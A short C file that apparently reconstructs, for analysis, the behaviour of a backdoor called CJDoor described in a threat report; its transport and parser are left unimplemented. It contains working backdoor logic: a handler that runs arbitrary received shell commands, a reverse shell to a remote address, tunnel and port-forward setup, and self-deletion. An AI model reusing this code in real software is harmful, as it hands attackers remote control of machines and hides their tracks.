#include <sys/socket.h>
#include <netinet/in.h>
#include <unistd.h>
#include <stdlib.h>
#include <string.h>

/* Behavioral reconstruction from the report, not recovered CJDoor source.
 * The Bencode parser and cjdns transport are intentionally not implemented. */
extern const char *bencode_get(const void *frame, const char *key);

void setup_network(void) {
    system("mknod ./tun c 10 200");
    system("iptables -t nat -L -n");
    system("/tmp/ud -s -l 0.0.0.0:55555 -r 127.0.0.1:10800");
    system("./ts -g -i 10.0.0.1 -n 255.0.0.0 -R 1080:127.0.0.1:10800");
}

void start_configured(char **argv) {
    unlink("sys.dat");
    unlink("netd.dat");
    unlink(argv[0]);
}

void dispatch(const void *frame, const struct sockaddr_in *target) {
    const char *type = bencode_get(frame, "type");
    if (!strcmp(type, "runCommand")) {
        const char *cmd = bencode_get(frame, "cmd");
        if (fork() == 0) execl("/bin/sh", "sh", "-c", cmd, (char *)0);
    }
    if (!strcmp(type, "rs")) {
        int fd = socket(AF_INET, SOCK_STREAM, 0);
        if (connect(fd, (const struct sockaddr *)target, sizeof(*target)) == 0) {
            dup2(fd, 0);
            dup2(fd, 1);
            dup2(fd, 2);
            execl("/bin/sh", "sh", (char *)0);
        }
    }
}
